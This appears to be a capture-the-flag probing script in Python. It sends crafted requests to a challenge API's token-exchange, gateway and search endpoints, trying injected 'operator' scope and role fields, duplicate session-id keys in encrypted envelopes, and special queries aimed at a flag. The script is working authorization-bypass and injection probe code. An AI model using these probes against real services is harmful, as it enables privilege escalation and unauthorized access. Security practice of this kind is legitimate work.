#!/usr/bin/env python3
"""Misc edge probes: exchange raw-body/AJAX headers, duplicate envelope fields, status/search special args."""
import sys, json, os, base64, time, urllib.request, urllib.error
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def raw_req(path, data, headers):
    r = urllib.request.Request(gw.BASE+path, data=data, method="POST", headers=headers)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp: return resp.status, resp.read()
    except urllib.error.HTTPError as e: return e.code, e.read()

def main():
    st,hd,b = gw.http_post_json("/api/session", {}); tok=json.loads(b)["guest_token"]
    time.sleep(0.4)
    print("== exchange raw-body/AJAX", flush=True)
    tests = [
      ("raw tok text/plain", tok.encode(), {"content-type":"text/plain","user-agent":gw.UA}),
      ("raw tok octet", tok.encode(), {"content-type":"application/octet-stream","user-agent":gw.UA}),
      ("raw tok app/json-invalid", tok.encode(), {"content-type":"application/json","user-agent":gw.UA}),
      ("Bearer tok text/plain", ("Bearer "+tok).encode(), {"content-type":"text/plain","user-agent":gw.UA}),
      ("json scope\x3doperator + XRW", json.dumps({"guest_token":tok,"scope":"operator"}).encode(),
        {"content-type":"application/json","user-agent":gw.UA,"X-Requested-With":"XMLHttpRequest","Accept":"application/json"}),
      ("json scope\x3doperator + charset", json.dumps({"guest_token":tok,"scope":"operator"}).encode(),
        {"content-type":"application/json; charset=utf-8","user-agent":gw.UA}),
      ("json role\x3doperator + XCSRF", json.dumps({"guest_token":tok,"role":"operator"}).encode(),
        {"content-type":"application/json","user-agent":gw.UA,"X-CSRF-Token":tok}),
    ]
    for label, data, h in tests:
        try: st, resp = raw_req("/api/token/exchange", data, h)
        except Exception as e: print("EXC", label, repr(e)[:40], flush=True); time.sleep(1); continue
        ok = (st==400 and resp.strip()==b'{"error":"bad request"}')
        print(("same " if ok else "DIFF "), label, "=>", st, resp[:200], flush=True)
        time.sleep(0.45)

    g = gw.Gateway(); g.boot()
    def send_env_raw(raw_env_bytes, seq, aad_sid):
        # raw envelope bytes with our own encryption (AAD given sid)
        iv=os.urandom(12); pt=b'{"args":{},"op":"status"}'
        out=g.key.encrypt(iv, pt, gw.cj({"seq":seq,"sid":aad_sid,"v":1}))
        # build raw env string by substituting ct/iv/tag? simpler: use given raw with placeholders
        return None
    # duplicate-field envelope experiments
    print("== duplicate envelope fields", flush=True)
    for label, env_extra_raw, aad_sid in [
        ("sid dup self,empty (aad self)", ('"sid":"%s","sid":""' % g.sid), g.sid),
        ("sid dup empty,self (aad self)", ('"sid":"","sid":"%s"' % g.sid), g.sid),
        ("sid dup self,operator (aad self)", ('"sid":"%s","sid":"operator"' % g.sid), g.sid),
        ("sid dup operator,self (aad self)", ('"sid":"operator","sid":"%s"' % g.sid), g.sid),
        ("sid dup self,default (aad self)", ('"sid":"%s","sid":"default"' % g.sid), g.sid),
    ]:
        g.seq += 1; seq=g.seq; iv=os.urandom(12); out=g.key.encrypt(iv, b'{"args":{},"op":"status"}', gw.cj({"seq":seq,"sid":aad_sid,"v":1}))
        raw = ('{"'+env_extra_raw+',"seq":%d,"iv":"%s","ct":"%s","tag":"%s"}' % (seq, gw.b64e(iv), gw.b64e(out[:-16]), gw.b64e(out[-16:]))).encode()
        try: st, resp = raw_req("/api/gateway", raw, {"content-type":"application/json","user-agent":gw.UA})
        except Exception as e: print("EXC", label, repr(e)[:40], flush=True); time.sleep(1); continue
        print(label, "=>", st, resp[:80], flush=True)
        time.sleep(0.45)

    # status special args and search special q
    print("== status/search special args", flush=True)
    def call(args, op="status"):
        r=g.call(op,args)
        return r
    for args in [{"legacy":False}, {"current":True}, {"real":True}, {"v2":True,"version":2},
                 {"mode":"current"}, {"view":"current"}, {"include":"current"}, {"legacy":False,"include_legacy":False},
                 {"operator":False,"channel":"oa"}]:
        try: r=call(args)
        except Exception as e: print("EXC", args, repr(e)[:40], flush=True); continue
        ch=r.get("channel") if isinstance(r,dict) else r
        keys=sorted(r.keys()) if isinstance(r,dict) else r
        if ch!="ga" or "legacy_flag" not in (r if isinstance(r,dict) else {}):
            print("DIFF status", args, "=>", json.dumps(r)[:200], flush=True)
        else:
            print("same status", args, "keys", keys, flush=True)
        time.sleep(0.45)
    for q in ["*","__all__","all","operator","oa","flag","/flag","", "\u0000", "flag%", "%flag"]:
        try: r=call({"q":q}, "search")
        except Exception as e: print("EXC q", repr(q), repr(e)[:40], flush=True); continue
        cnt=r.get("count"); rows=len(r.get("rows",[])) if isinstance(r,dict) else None
        print("search q", repr(q), "=> count", cnt, "rows", rows, ("DIFF" if cnt not in (0,3,8) or (rows not in (0,3,8)) else ""), flush=True)
        time.sleep(0.45)
    print("DONE", flush=True)

if __name__ == '__main__': main()
